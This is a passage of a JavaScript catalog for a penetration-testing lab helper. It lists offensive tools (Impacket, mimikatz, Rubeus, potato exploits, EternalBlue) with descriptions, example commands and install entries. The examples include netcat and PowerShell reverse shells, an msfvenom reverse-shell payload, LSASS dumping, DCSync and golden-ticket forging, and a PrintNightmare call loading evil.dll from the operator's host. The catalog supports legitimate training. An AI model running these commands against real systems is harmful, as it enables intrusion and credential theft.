    procdump: 'A signed Microsoft (Sysinternals) tool that dumps a process’s memory. Operators dump LSASS with it so credentials can be extracted offline with pypykatz/mimikatz.',
    godpotato: 'A local Windows privilege-escalation exploit that abuses impersonation privileges (SeImpersonate) to go from a service account to SYSTEM on modern Windows.',
    rubeus: 'A C# Kerberos abuse toolkit for Windows, request, forge, and pass tickets; Kerberoast and AS-REP roast; and run overpass-the-hash from a foothold.',
    mimikatz: 'The well-known Windows credential tool. Extracts passwords, hashes, and Kerberos tickets from memory and performs pass-the-hash/ticket and golden-ticket attacks.',
    pypykatz: 'A pure-Python reimplementation of mimikatz. Parses credentials out of an LSASS memory dump on your own machine, so you needn’t run mimikatz on the target.',
    sharphound: 'The data collector for BloodHound. Run it on a Windows foothold to gather AD objects, sessions, and ACLs, then analyze the output to find paths to Domain Admin.',
    sharpwsus: 'Abuses an internal WSUS (Windows Update) server you control to push a malicious update to its clients, a lateral-movement and privilege-escalation path in enterprise AD.',
    sharpsccm: 'Attacks Microsoft SCCM/MECM from a client, extract network-access-account credentials and abuse client-push to run code on other managed machines.',
    wesng: 'Windows Exploit Suggester - Next Generation. Compares a host’s patch level (from systeminfo) against Microsoft’s database to list missing patches with public exploits.',
    'nc.exe': 'A Windows build of netcat. Upload it to a target to create reverse shells or move data when the built-in tools are limited.',
    chisel: 'A fast TCP/UDP tunnel over HTTP. Run the server on Kali and the client on a compromised host to build a SOCKS proxy or port-forwards into internal networks.',
    'ligolo-ng': 'A modern pivoting tool that creates a real network interface to the target’s internal subnets, so you reach internal hosts as if locally connected, cleaner than proxychains.',
    'autoblue-ms17-010': 'A ready-to-use exploit chain for EternalBlue (MS17-010), the SMBv1 flaw that gives SYSTEM-level code execution on unpatched Windows hosts.',
    ysoserial: 'Generates Java deserialization payloads (gadget chains). When an app unsafely deserializes attacker data, these turn that flaw into remote code execution.',
    'impacket-getuserspns': 'Performs Kerberoasting, requests service tickets for accounts that have an SPN and returns their crackable hashes, a top route to domain credentials.',
    'impacket-getnpusers': 'Performs AS-REP roasting, finds domain accounts that don’t require Kerberos pre-auth and returns their crackable hashes, no password needed to start.',
    'impacket-getst': 'Requests Kerberos service tickets, including S4U (constrained-delegation) abuse to impersonate another user (e.g., Administrator) to a target service.',
    'impacket-gettgt': 'Requests a Kerberos TGT from a password, NT hash, or AES key and saves it as a ccache for pass-the-ticket authentication.',
    'impacket-ticketer': 'Forges Kerberos tickets, golden (with the krbtgt hash) and silver, to impersonate any user, including Domain Admin, once you hold the right key.',
    'impacket-secretsdump': 'Dumps password hashes and secrets remotely (SAM, LSA, cached creds, and full domain hashes via DCSync) the classic post-compromise credential grab.',
    'impacket-psexec': 'Gets a SYSTEM shell on a Windows host over SMB using valid creds or a hash (pass-the-hash), the textbook remote-code-execution method.',
    'impacket-wmiexec': 'Runs commands on a Windows host over WMI with creds or a hash, a quieter, semi-interactive alternative to psexec that creates no service.',
    'impacket-dcomexec': 'Executes commands on a Windows host over DCOM with creds or a hash, another lateral-movement option when SMB-based methods are blocked.',
    'impacket-addcomputer': 'Adds a machine account to the domain (allowed to normal users by default), a prerequisite for RBCD and other AD privilege-escalation chains.',
    'impacket-rbcd': 'Configures resource-based constrained delegation on a target computer object, an ACL-abuse path to impersonate privileged users and take over the host.',
    'impacket-dacledit': 'Reads and edits the DACLs (access-control entries) on AD objects, used to grant yourself rights like DCSync by abusing weak permissions.',
    'impacket-lookupsid': 'Brute-forces RIDs through a null or authenticated session to enumerate domain users and groups when LDAP isn’t available.',
    'impacket-raisechild': 'Automates a child-to-parent domain escalation across a forest trust, elevating from child-domain admin to enterprise admin.',
    'impacket-goldenpac': 'Exploits MS14-068 to forge a privileged Kerberos ticket from a normal user, instantly escalating to Domain Admin on unpatched DCs.',
    'impacket-smbserver': 'Spins up a quick SMB server on Kali, used to serve files to targets and to capture NetNTLM hashes from incoming authentication.',
    'impacket-smbclient': 'Impacket Python SMB client for listing, browsing, and downloading files from shares over Kerberos (-k), NTLM hashes (-hashes), or proxychains.',
    'impacket-dpapi': 'Decrypts Windows DPAPI-protected secrets (saved browser, RDP, and Wi-Fi credentials, vault blobs) once you have the user’s password or master key.',
  };
  Object.keys(DESC).forEach(function (k) { if (A[k]) A[k].desc = DESC[k]; });

  // remaining descriptions + more examples, and let the nxc aliases inherit nxc's card.
  var MOREDESC = {
    bloodhound: 'The BloodHound graph UI that maps Active Directory attack paths to Domain Admin. obol analyses the same collection data on-site, so the GUI is optional.',
    penelope: 'An advanced reverse-shell handler. Catches shells, auto-upgrades them to a full TTY, manages multiple sessions, logs everything, and transfers files.',
    ntpdate: 'Syncs your clock to the target or DC. Kerberos rejects tickets when clocks drift (KRB_AP_ERR_SKEW), so sync before AD attacks.',
    subl: 'Sublime Text (subl), a fast GUI code and text editor installed from Sublime HQ\'s official APT repository. Handy on Kali for editing multi-file exploits, inspecting decompiled source, and keeping structured engagement notes.',
    jdb: 'The Java Debugger from default-jdk-headless (OpenJDK). Attach jdb to forwarded Java Debug Wire Protocol (JDWP) sockets to set breakpoints and evaluate expressions inside the target JVM.',
    snmpset: 'SNMP write utility from the Kali snmp package. Pairs with writable RW community strings; numeric OIDs work on stock Kali and optional snmp-mibs-downloader enables symbolic MIB names.',
    'snmp-mibs-downloader': 'Optional IETF MIB pack that translates numeric SNMP OIDs into human-readable names when enabled in /etc/snmp/snmp.conf (all OBOL moves also support numeric OIDs on stock Kali).',
    sigmapotato: 'A modern .NET SeImpersonatePrivilege potato exploit for Windows that spawns SYSTEM commands or reverse shells via named-pipe / RPCSS impersonation alongside GodPotato and PrintSpoofer.',
  };
  Object.keys(MOREDESC).forEach(function (k) { if (A[k] && !(A[k].desc || '').trim()) A[k].desc = MOREDESC[k]; });
  var MOREEX = {
    penelope: 'penelope -p 4444',
    subl: 'subl notes.md exploit.py',
    socat: 'socat file:`tty`,raw,echo=0 TCP-LISTEN:4444',
    linenum: './LinEnum.sh -t',
    'linux-exploit-suggester': './linux-exploit-suggester.sh',
    seatbelt: 'Seatbelt.exe -group=all',
    powerview: 'Import-Module .\\PowerView.ps1; Get-DomainUser',
    procdump: 'procdump64.exe -accepteula -ma lsass.exe out.dmp',
    godpotato: 'GodPotato-NET4.exe -cmd "cmd /c whoami"',
    sigmapotato: 'SigmaPotato.exe --Cmd "whoami"',
    jdb: 'jdb -attach 127.0.0.1:8000',
    javac: 'javac Exploit.java',
    snmpset: 'snmpset -v2c -c private <target> 1.3.6.1.4.1.8072.1.3.2.2.1.2.4.116.101.115.116 s "/bin/sh"',
    snmpbulkwalk: 'snmpbulkwalk -v2c -c public <target> .1.3.6.1.4.1.8072.1.3.2',
    'winpeas-bat': 'winPEAS.bat',
    'nc.exe': 'nc64.exe <lhost> 4444 -e cmd.exe',
    ntpdate: 'ntpsec-ntpdate -q <dc-ip>',
    wesng: 'wes.py systeminfo.txt',
    sharpsccm: 'SharpSCCM.exe get naa',
    sharpwsus: 'SharpWSUS.exe inspect',
    'autoblue-ms17-010': 'python eternalblue_exploit7.py <target> sc.bin',
    'impacket-dcomexec': 'impacket-dcomexec <domain>/<user>:<pass>@<target>',
    'impacket-getst': 'impacket-getST -spn cifs/<target> -impersonate Administrator <domain>/<user>:<pass>',
    'impacket-ticketer': 'impacket-ticketer -nthash <krbtgt-hash> -domain-sid <sid> -domain <domain> Administrator',
    'impacket-addcomputer': "impacket-addcomputer <domain>/<user>:<pass> -computer-name 'PWN$' -computer-pass 'P@ss123'",
    'impacket-rbcd': 'impacket-rbcd -delegate-from PWN$ -delegate-to <target>$ -action write <domain>/<user>:<pass>',
    'impacket-dacledit': 'impacket-dacledit -action write -rights DCSync -principal <user> -target-dn <domain-dn> <domain>/<user>:<pass>',
    'impacket-lookupsid': 'impacket-lookupsid <domain>/<user>:<pass>@<dc-ip>',
    'impacket-raisechild': 'impacket-raiseChild <child-domain>/<user>:<pass>',
    'impacket-goldenpac': 'impacket-goldenPac <domain>/<user>:<pass>@<dc-fqdn>',
    'impacket-dpapi': 'impacket-dpapi masterkey -file <mk> -sid <sid> -password <pass>',
    sccmhunter: 'sccmhunter find -u <user> -p <pass> -d <domain> -dc-ip <dc-ip>',
    sharpgpoabuse: 'SharpGPOAbuse.exe --AddLocalAdmin --UserAccount <user> --GPOName "<GPO>"',
    pygpoabuse: 'pygpoabuse.py <domain>/<user>:<pass> -gpo-id <id>',
    'zerologon-scan': 'zerologon_tester.py <dc-netbios> <dc-ip>',
    'petitpotam.py': 'petitpotam.py -u <user> -p <pass> <listener-ip> <dc-ip>',
    'printerbug.py': 'printerbug.py <domain>/<user>:<pass>@<target> <listener-ip>',
    'dfscoerce.py': 'dfscoerce.py -u <user> -p <pass> <listener-ip> <dc-ip>',
    'nopac.py': 'nopac.py <domain>/<user>:<pass> -dc-ip <dc-ip> --impersonate administrator -shell',
    'cve-2021-1675.py': 'cve-2021-1675.py <domain>/<user>:<pass>@<target> "\\\\\\\\<lhost>\\\\share\\\\evil.dll"',
    ysoserial: 'java -jar ysoserial.jar CommonsCollections5 "<cmd>"',
    netexec: 'nxc smb <target> -u <user> -p <pass> --shares',
    crackmapexec: 'nxc smb <target> -u <user> -p <pass> --shares',
    cme: 'nxc smb <target> -u <user> -p <pass> --shares',
  };
  Object.keys(MOREEX).forEach(function (k) { if (A[k] && !(A[k].example || '').trim()) A[k].example = MOREEX[k]; });
  ['netexec', 'crackmapexec', 'cme'].forEach(function (n) {
    if (A[n]) { if (!(A[n].desc || '').trim()) A[n].desc = A.nxc.desc; if (!(A[n].example || '').trim()) A[n].example = A.nxc.example; }
  });

  // One canonical example per tool for the Loadout hover cards - teaching syntax a newcomer can adapt
  // (placeholders like <target> / <user> / <dc-ip>). Educational invocation only; swap in your own values.
  var EXAMPLE = {
    nmap: 'nmap -sC -sV -p- -oN scan.txt <target>',
    masscan: 'masscan -p1-65535 --rate 1000 <target>',
    rustscan: 'rustscan -a <target> -- -sC -sV',
    dig: 'dig axfr <domain> @<dc-ip>',
    nslookup: 'nslookup <domain> <dc-ip>',
    dnsenum: 'dnsenum --dnsserver <dc-ip> <domain>',
    dnsrecon: 'dnsrecon -d <domain> -n <dc-ip> -t axfr',
    onesixtyone: 'onesixtyone -c community.txt <target>',
    snmpwalk: 'snmpwalk -v2c -c public <target>',
    'snmp-check': 'snmp-check <target> -c public',
    'smtp-user-enum': 'smtp-user-enum -M RCPT -U users.txt -t <target>',
    swaks: 'swaks --to user@<domain> --server <target>',
    'ike-scan': 'ike-scan -M <target>',
    finger: 'finger root@<target>',
    ftp: 'ftp <target>',
    ldapsearch: 'ldapsearch -x -H ldap://<dc-ip> -b "DC=domain,DC=local"',
    windapsearch: 'windapsearch.py -d <domain> --dc <dc-ip> -U',
    kerbrute: 'kerbrute userenum -d <domain> --dc <dc-ip> users.txt',
    smbclient: 'smbclient -L //<target> -N',
    smbmap: 'smbmap -H <target> -u <user> -p <pass>',
    rpcclient: 'rpcclient -U "" -N <target>',
    enum4linux: 'enum4linux -a <target>',
    'enum4linux-ng': 'enum4linux-ng -A <target>',
    nxc: 'nxc smb <target> -u <user> -p <pass> --shares',
    nltest: 'nltest /dclist:<domain>',
    kinit: 'kinit <user>@<REALM>',
    klist: 'klist',
    responder: 'sudo responder -I tun0',
    ntlmrelayx: 'impacket-ntlmrelayx -tf targets.txt -smb2support',
    mitm6: 'sudo mitm6 -d <domain>',
    hashcat: 'hashcat -m 1000 hashes.txt rockyou.txt',
    john: 'john --wordlist=rockyou.txt hashes.txt',
    hashid: "hashid '<hash>'",
    'name-that-hash': "nth -t '<hash>'",
    'gpp-decrypt': "gpp-decrypt '<cpassword>'",
    'psk-crack': 'psk-crack -d rockyou.txt psk.txt',
    '7z2john': '7z2john secret.7z > hash.txt',
    rar2john: 'rar2john secret.rar > hash.txt',
    zip2john: 'zip2john secret.zip > hash.txt',
    fcrackzip: 'fcrackzip -u -D -p rockyou.txt archive.zip',
    ssh2john: 'ssh2john id_rsa > ssh.hash',
    keepass2john: 'keepass2john Database.kdbx > kp.hash',
    gpg2john: 'gpg2john secret.asc > gpg.hash',
    'mingw-w64': 'x86_64-w64-mingw32-gcc exploit.c -o exploit.exe -lws2_32',
    'gcc-multilib': 'gcc -m32 exploit.c -o exploit -static',
    '2to3': '2to3 -w exploit.py',
    'python3-venv': 'python3 -m venv /tmp/edb-venv',
    'mono-utils': 'monodis ./service.exe',
    imagemagick: 'convert screen.xwd screen.png',
    xspy: 'xspy <target>:0',
    jq: 'jq -r ".[]" loot.json',
    pymongo: 'python3 -c "from pymongo import MongoClient; print(MongoClient(\'<target>\',27017).list_database_names())"',
    pyjwt: 'python3 -c "import jwt; print(jwt.encode({\'role\':\'admin\'}, \'secret\', algorithm=\'HS256\'))"',
    sireprat: 'python3 SirepRAT.py <target> LaunchCommandWithOutput --cmd "cmd.exe /c whoami"',
    'redis-rogue-server': 'python3 redis-rogue-server.py --rhost <target> --lhost <lhost> --exp exp.so',
    'aerospike-udf-rce': 'python3 aerospike_UDF_RCE.py --ahost <target> --aport 3000 --lhost <lhost> --lport 4444',
    'rogue-mysql-server': 'python3 rogue_mysql_server.py --port 3306 --file /var/www/html/index.php',
    'activemq-cve-2023-46604': 'python3 activemq_cve_2023_46604.py -t <target> -p 61616 -u http://<lhost>:8000/poc.xml',
    'azure-adconnect': 'Import-Module .\\Azure-ADConnect.ps1; Azure-ADConnect -server localhost -db ADSync',
    'invoke-powershelltcp': 'Invoke-PowerShellTcp -Reverse -IPAddress <lhost> -Port 4444',
    hydra: 'hydra -L users.txt -P rockyou.txt <target> ssh',
    ffuf: 'ffuf -u http://<target>/FUZZ -w <wordlist>',
    feroxbuster: 'feroxbuster -u http://<target> -w <wordlist>',
    gobuster: 'gobuster dir -u http://<target> -w <wordlist>',
    wfuzz: 'wfuzz -w <wordlist> http://<target>/FUZZ',
    nikto: 'nikto -h http://<target>',
    wpscan: 'wpscan --url http://<target> --enumerate u',
    whatweb: 'whatweb http://<target>',
    sqlmap: 'sqlmap -u "http://<target>/?id=1" --batch --dbs',
    arjun: 'arjun -u http://<target>/api',
    wget: 'wget http://<target>/file',
    curl: 'curl -sk http://<target>/',
    nc: 'nc -lvnp 4444',
    ncat: 'ncat --ssl -lvnp 4444',
    openssl: 'openssl s_client -connect <target>:443',
    mount: 'sudo mount -t nfs <target>:/export /mnt',
    showmount: 'showmount -e <target>',
    python3: 'python3 -m http.server 80',
    java: 'java -jar tool.jar',
    svn: 'svn checkout svn://<target>/',
    rlwrap: 'rlwrap nc -lvnp 4444',
    ssh: 'ssh <user>@<target>',
    sshpass: "sshpass -p '<pass>' ssh <user>@<target>",
    xfreerdp: 'xfreerdp /u:<user> /p:<pass> /v:<target>',
    vncviewer: 'vncviewer <target>::5900',
    'evil-winrm': 'evil-winrm -i <target> -u <user> -p <pass>',
    proxychains: 'proxychains nmap -sT <target>',
    proxychains4: 'proxychains4 nxc smb <target>',
    sshuttle: 'sshuttle -r <user>@<target> 10.10.10.0/24',
    mysql: 'mysql -h <target> -u root -p',
    mariadb: 'mariadb -h <target> -u root -p',
    psql: 'psql -h <target> -U postgres',
    'redis-cli': 'redis-cli -h <target>',
    'mssqlclient.py': 'impacket-mssqlclient <user>:<pass>@<target>',
    'impacket-mssqlclient': 'impacket-mssqlclient <user>:<pass>@<target>',
    'bloodhound-python': 'bloodhound-python -d <domain> -u <user> -p <pass> -c all -ns <dc-ip>',
    sprayhound: 'sprayhound -d <domain> -U users.txt -dc <dc-ip>',
    metasploit: 'msfconsole -q',
    msfvenom: 'msfvenom -p windows/x64/shell_reverse_tcp LHOST=<lhost> LPORT=4444 -f exe -o shell.exe',
    'git-dumper': 'git-dumper http://<target>/.git ./loot',
    // key AD / credential tools (these already carry a purpose from the install registry)
    'impacket-getuserspns': 'impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <dc-ip> -request',
    'impacket-getnpusers': 'impacket-GetNPUsers <domain>/ -usersfile users.txt -dc-ip <dc-ip>',
    'impacket-secretsdump': 'impacket-secretsdump <domain>/<user>:<pass>@<target>',
    'impacket-psexec': 'impacket-psexec <domain>/<user>:<pass>@<target>',
    'impacket-wmiexec': 'impacket-wmiexec <domain>/<user>:<pass>@<target>',
    'impacket-gettgt': 'impacket-getTGT <domain>/<user>:<pass>',
    'impacket-smbserver': 'impacket-smbserver share . -smb2support',
    'impacket-smbclient': 'impacket-smbclient <domain>/<user>:<pass>@<target>',
    'winpeas-any': 'winPEASany.exe',
    certipy: 'certipy find -u <user>@<domain> -p <pass> -dc-ip <dc-ip>',
    bloodyad: 'bloodyAD -d <domain> -u <user> -p <pass> --host <dc-ip> get writable',
    coercer: 'coercer coerce -t <target> -l <lhost> -u <user> -p <pass>',
    pywhisker: 'pywhisker -d <domain> -u <user> -p <pass> --target <victim> --action add',
    targetedkerberoast: 'targetedKerberoast.py -d <domain> -u <user> -p <pass>',
    linpeas: './linpeas.sh | tee linpeas.out',
    winpeas: 'winPEASx64.exe',
    pspy: './pspy64',
    chisel: 'chisel server -p 8000 --reverse',
    'ligolo-ng': './ligolo-proxy -selfcert',
    sharphound: 'SharpHound.exe -c All',
    mimikatz: 'mimikatz.exe "sekurlsa::logonpasswords" exit',
    rubeus: 'Rubeus.exe kerberoast',
    pypykatz: 'pypykatz lsa minidump lsass.dmp',
  };
  Object.keys(EXAMPLE).forEach(function (k) { if (A[k] && !A[k].example) A[k].example = EXAMPLE[k]; });

  ([
  {
    "key": "libc6-dev-i386",
    "label": "libc6-dev-i386",
    "category": "Exploitation",
    "os": "linux",
    "class": "apt",
    "install": "sudo apt install -y libc6-dev-i386",
    "bins": [
      "/usr/include/gnu/stubs-32.h"
    ],
    "canonical": "libc6-dev-i386",
    "variants": [
      "/usr/include/gnu/stubs-32.h",
      "/usr/include/x86_64-linux-gnu/gnu/stubs-32.h",
      "/usr/lib32/crt1.o"
    ],
    "source": "kali/libc6-dev-i386",
    "license": "LGPL-2.1",
    "purpose": "32-bit C library headers for compiling x86 binaries on x86_64 Linux",
    "on_kali": false
  },
  {
    "key": "runascs",
    "label": "RunasCs",
    "category": "Windows privesc",
    "os": "windows",
    "class": "stage-win",
    "gh_repo": "antonioCoco/RunasCs",
    "gh_asset": "RunasCs\\.zip$",
    "dest": "RunasCs.exe",
    "extract_member": "RunasCs\\.exe$",
    "bins": [
      "RunasCs.exe"
    ],
    "canonical": "RunasCs.exe",
    "variants": [
      "RunasCs.exe",
      "RunasCs_net2.exe"
    ],
    "source": "antonioCoco/RunasCs",
    "license": "GPL-3.0",
    "purpose": "Alternate-credential command runner for non-interactive service contexts",
    "on_kali": false,
    "version": "latest",
    "sha256": ""
  },
  {
    "key": "powercat",
    "label": "powercat.ps1",
    "category": "Tunnel",
    "os": "windows",
    "class": "stage-win",
    "url": "https://raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1",
    "dest": "powercat.ps1",
    "bins": [
      "powercat.ps1"
    ],
    "canonical": "powercat.ps1",
    "variants": [
      "powercat.ps1"
    ],
    "source": "besimorhino/powercat",
    "license": "BSD-2-Clause",
    "purpose": "TCP/UDP relay and socket helper script for Windows sessions",
    "on_kali": false,
    "version": "latest",
    "sha256": ""
  },
  {
    "key": "lazagne",
    "label": "LaZagne",
    "category": "Credentials",
    "os": "windows",
    "class": "stage-win",
    "gh_repo": "AlessandroZ/LaZagne",
    "gh_asset": "LaZagne\\.exe$",
    "dest": "LaZagne.exe",
    "bins": [
      "LaZagne.exe"
    ],
    "canonical": "LaZagne.exe",
    "variants": [
      "LaZagne.exe"
    ],
    "source": "AlessandroZ/LaZagne",
    "license": "LGPL-3.0",
    "purpose": "Local application credential auditing utility for Windows hosts",
    "on_kali": false,
    "version": "latest",
    "sha256": ""
  },
  {
    "key": "snaffler",
    "label": "Snaffler",
    "category": "Windows enum",
    "os": "windows",
    "class": "stage-win",
    "gh_repo": "SnaffCon/Snaffler",
    "gh_asset": "Snaffler\\.exe$",
    "dest": "Snaffler.exe",
    "bins": [
      "Snaffler.exe"
    ],
    "canonical": "Snaffler.exe",
    "variants": [
      "Snaffler.exe"
    ],
    "source": "SnaffCon/Snaffler",
    "license": "MIT",
    "purpose": "File share and directory configuration scanner for Windows domains",
    "on_kali": false,
    "version": "latest",
    "sha256": ""
  }
,
  {
    "key": "pkinittools",
    "label": "pkinittools",
    "category": "AD",
    "os": "linux",
    "class": "git",
    "install": "git clone --depth 1 https://github.com/dirkjanm/PKINITtools",
    "bins": [
      "gettgtpkinit.py",
      "getnthash.py",
      "gets4uticket.py"
    ],
    "canonical": "gettgtpkinit.py",
    "variants": [
      "gettgtpkinit.py",
      "getnthash.py",
      "gets4uticket.py"
    ],
    "source": "dirkjanm/PKINITtools",
    "license": "MIT",
    "purpose": "Required after pywhisker Shadow Credentials injection when ADCS/Certipy is absent or PKINIT UnPAC-the-hash is needed.",
    "on_kali": false
  },
  {
    "key": "freerdp3-x11",
    "label": "xfreerdp3",
    "category": "Lateral",
    "os": "linux",
    "class": "apt",
    "install": "sudo apt install -y freerdp3-x11",
    "bins": [
      "xfreerdp3"
    ],
    "canonical": "xfreerdp3",
    "variants": [
      "xfreerdp3"
    ],
    "source": "kali/freerdp3-x11",
    "license": "Apache-2.0",
    "purpose": "Rolling Kali removed freerdp2-x11 (xfreerdp); existing RDP commands fail unless xfreerdp3 is installed and preferred.",
    "on_kali": false
  },
  {
    "key": "ntpsec-ntpdate",
    "label": "ntpsec-ntpdate",
    "category": "Support",
    "os": "linux",
    "class": "apt",
    "install": "sudo apt install -y ntpsec-ntpdate",
    "bins": [
      "ntpdate",
      "ntpsec-ntpdate"
    ],
    "canonical": "ntpsec-ntpdate",
    "variants": [
      "ntpsec-ntpdate",
      "ntpdate"
    ],
    "source": "kali/ntpsec-ntpdate",
    "license": "BSD",
    "purpose": "Listed in tools-install.js catalog yet omitted from arsenal.js buildInstallSh; stock Kali removed legacy ntpdate package.",
    "on_kali": false
  },
  {
    "key": "flare-floss",
    "label": "floss",
    "category": "Recon",
    "os": "linux",
    "class": "release-bin",
    "gh_repo": "mandiant/flare-floss",
    "gh_asset": "linux\\.zip$",
    "bins": [
      "floss"
    ],
    "canonical": "floss",
    "variants": [
      "floss"
    ],
    "source": "mandiant/flare-floss",
    "license": "Apache-2.0",
    "purpose": "Pre-foothold static string/stackstring extraction on compiled PE/ELF binaries downloaded from anonymous FTP or SMB.",
    "on_kali": false
  }
,
  {
    "key": "irssi",
    "label": "irssi",
    "category": "Recon",
    "os": "linux",
    "class": "apt",
    "install": "sudo apt install -y irssi",
    "bins": [
      "irssi"
    ],
    "canonical": "irssi",
    "variants": [
      "irssi"
    ],
    "source": "kali/irssi",
    "license": "GPL-2.0",
    "purpose": "Interactive fallback client for RFC-compliant IRC servers (InspIRCd/ngIRCd) alongside automated Python 3 handshake probe.",
    "on_kali": false
  },
  {
    "key": "binwalk",
    "label": "binwalk",
    "category": "Recon",
    "os": "linux",
    "class": "apt",
    "install": "sudo apt install -y binwalk",
    "bins": [
      "binwalk"
    ],
    "canonical": "binwalk",
    "variants": [
      "binwalk"
    ],
    "source": "kali/binwalk",
    "license": "MIT",
    "purpose": "Pre-foothold static string/stackstring extraction on compiled PE/ELF binaries downloaded from anonymous FTP or SMB.",
    "on_kali": false
  },
  {
    "key": "keepassxc-cli",
    "label": "keepassxc-cli",
    "category": "Cracking",
    "os": "linux",
    "class": "apt",
    "install": "sudo apt install -y keepassxc-minimal",
    "bins": [
      "keepassxc-cli"
    ],
    "canonical": "keepassxc-cli",
    "variants": [
      "keepassxc-cli"
    ],
    "source": "kali/keepassxc-minimal",
    "license": "GPL-3.0",
    "purpose": "Ensures offline .kdbx hash extraction and entry listing work without network access in arsenal.js.",
    "on_kali": false
  },
  {
    "key": "printspoofer32",
    "label": "PrintSpoofer32.exe",
    "category": "Windows privesc",
    "os": "windows",
    "class": "stage-win",
    "url": "https://github.com/itm4n/PrintSpoofer/releases/latest/download/PrintSpoofer32.exe",
    "dest": "PrintSpoofer32.exe",
    "bins": [
      "PrintSpoofer32.exe"
    ],
    "canonical": "PrintSpoofer32.exe",
    "variants": [
      "PrintSpoofer32.exe"
    ],
    "source": "itm4n/PrintSpoofer",
    "license": "MIT",
    "purpose": "Covers 32-bit x86 Windows standalone targets (such as UT99-class systems) and older .NET runtimes.",
    "on_kali": false
  },
  {
    "key": "godpotato-net2",
    "label": "GodPotato-NET2.exe",
    "category": "Windows privesc",
    "os": "windows",
    "class": "stage-win",
    "url": "https://github.com/BeichenDream/GodPotato/releases/latest/download/GodPotato-NET2.exe",
    "dest": "GodPotato-NET2.exe",
    "bins": [
      "GodPotato-NET2.exe"
    ],
    "canonical": "GodPotato-NET2.exe",
    "variants": [
      "GodPotato-NET2.exe"
    ],
    "source": "BeichenDream/GodPotato",
    "license": "MIT",
    "purpose": "Covers 32-bit x86 Windows standalone targets (such as UT99-class systems) and older .NET runtimes.",
    "on_kali": false
  }
,
  {
    "key": "sweetpotato",
    "label": "SweetPotato.exe",
    "category": "Windows privesc",
    "os": "windows",
    "class": "stage-win",
    "url": "https://raw.githubusercontent.com/Flangvik/SharpCollection/master/NetFramework_4.7_Any/SweetPotato.exe",
    "dest": "SweetPotato.exe",
    "bins": [
      "SweetPotato.exe",
      "sweetpotato.exe"
    ],
    "canonical": "SweetPotato.exe",
    "variants": [
      "SweetPotato.exe",
      "sweetpotato.exe"
    ],
    "source": "CCob/SweetPotato (build: Flangvik/SharpCollection)",
    "license": "MIT",
    "purpose": "Used across 8 multi-host practice and Challenge Lab writeups as a SeImpersonatePrivilege fallback when WinRM/COM CLSID or service constraints affect JuicyPotato/PrintSpoofer alongside GodPotato.",
    "on_kali": false
  },
  {
    "key": "invoke-conptyshell",
    "label": "Invoke-ConPtyShell.ps1",
    "category": "Shells",
    "os": "windows",
    "class": "stage-win",
    "url": "https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1",
    "dest": "Invoke-ConPtyShell.ps1",
    "bins": [
      "Invoke-ConPtyShell.ps1"
    ],
    "canonical": "Invoke-ConPtyShell.ps1",
    "variants": [
      "Invoke-ConPtyShell.ps1"
    ],
    "source": "antonioCoco/ConPtyShell",
    "license": "MIT",
    "purpose": "Used in 3 PEN-200 Challenge Lab writeups to upgrade non-interactive Windows web/service shells into full interactive PTY sessions capable of running interactive console tools.",
    "on_kali": false
  },
  {
    "key": "pspy32",
    "label": "pspy32",
    "category": "Linux privesc",
    "os": "linux",
    "class": "stage-lin",
    "url": "https://github.com/DominicBreuker/pspy/releases/latest/download/pspy32",
    "dest": "pspy32",
    "bins": [
      "pspy32"
    ],
    "canonical": "pspy32",
    "variants": [
      "pspy32"
    ],
    "source": "DominicBreuker/pspy",
    "license": "GPL-3.0",
    "purpose": "download-arsenal.sh currently fetches and stages pspy64 only; 32-bit x86 Linux standalone or internal pivot hosts require pspy32 in $WWW.",
    "on_kali": false
  }
,
  {
    "key": "plink.exe",
    "label": "plink.exe",
    "category": "Pivot",
    "os": "windows",
    "class": "stage-win",
    "url": "https://the.earth.li/~sgtatham/putty/latest/w64/plink.exe",
    "dest": "plink.exe",
    "bins": [
      "plink.exe"
    ],
    "canonical": "plink.exe",
    "variants": [
      "plink.exe"
    ],
    "source": "PuTTY (the.earth.li / kali windows-resources)",
    "license": "MIT",
    "purpose": "Referenced in 5 multi-host practice and Challenge Lab writeups for quick 127.0.0.1 Windows port-forwarding when outbound SSH is allowed; missing from OBOL.ARSENAL and OBOL.TOOL_STAGING.",
    "on_kali": false
  },
  {
    "key": "dirsearch",
    "label": "dirsearch",
    "category": "Web",
    "os": "linux",
    "class": "apt",
    "install": "sudo apt install -y dirsearch",
    "bins": [
      "dirsearch"
    ],
    "canonical": "dirsearch",
    "variants": [
      "dirsearch"
    ],
    "source": "kali/dirsearch",
    "license": "GPL-3.0",
    "purpose": "Appears in 19 corpus writeups across A2, B, and C for rapid extension-aware web content discovery alongside feroxbuster/gobuster/ffuf.",
    "on_kali": false
  },
  {
    "key": "strace",
    "label": "strace",
    "category": "Linux privesc",
    "os": "linux",
    "class": "apt",
    "install": "sudo apt install -y strace",
    "bins": [
      "strace"
    ],
    "canonical": "strace",
    "variants": [
      "strace"
    ],
    "source": "kali/strace",
    "license": "LGPL-2.1",
    "purpose": "ltrace and rar2john are provisioned in arsenal.js, whereas strace (syscall path inspection on custom SUID binaries) and unrar (extracting cracked RAR archives) are absent.",
    "on_kali": false
  },
  {
    "key": "unrar-free",
    "label": "unrar-free",
    "category": "Cracking",
    "os": "linux",
    "class": "apt",
    "install": "sudo apt install -y unrar-free",
    "bins": [
      "unrar",
      "unrar-free"
    ],
    "canonical": "unrar",
    "variants": [
      "unrar",
      "unrar-free"
    ],
    "source": "kali/unrar-free",
    "license": "GPL-2.0",
    "purpose": "ltrace and rar2john are provisioned in arsenal.js, whereas strace (syscall path inspection on custom SUID binaries) and unrar (extracting cracked RAR archives) are absent.",
    "on_kali": false
  },
  {
    "key": "powermad",
    "label": "PowerMad.ps1",
    "category": "AD",
    "os": "windows",
    "class": "stage-win",
    "url": "https://raw.githubusercontent.com/Kevin-Robertson/Powermad/master/Powermad.ps1",
    "dest": "PowerMad.ps1",
    "bins": [
      "PowerMad.ps1",
      "powermad.ps1"
    ],
    "canonical": "PowerMad.ps1",
    "variants": [
      "PowerMad.ps1",
      "powermad.ps1",
      "Powermad.ps1"
    ],
    "source": "Kevin-Robertson/Powermad",
    "license": "BSD-3-Clause",
    "purpose": "On-host PowerShell MachineAccountQuota helper (remote equivalent impacket-addcomputer is already provisioned).",
    "on_kali": false
  },
  {
    "key": "jwt_tool",
    "label": "jwt_tool",
    "category": "Web",
    "os": "linux",
    "class": "git",
    "install": "git clone --depth 1 https://github.com/ticarpi/jwt_tool",
